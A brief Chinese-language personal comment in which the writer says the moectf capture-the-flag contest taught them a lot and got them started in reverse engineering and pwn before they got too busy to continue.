ww，moectf学到挺多东西的捏，入门了re和pwn，后面比较忙就没有继续做了qaq

Ciallo～(∠・ω< )⌒★
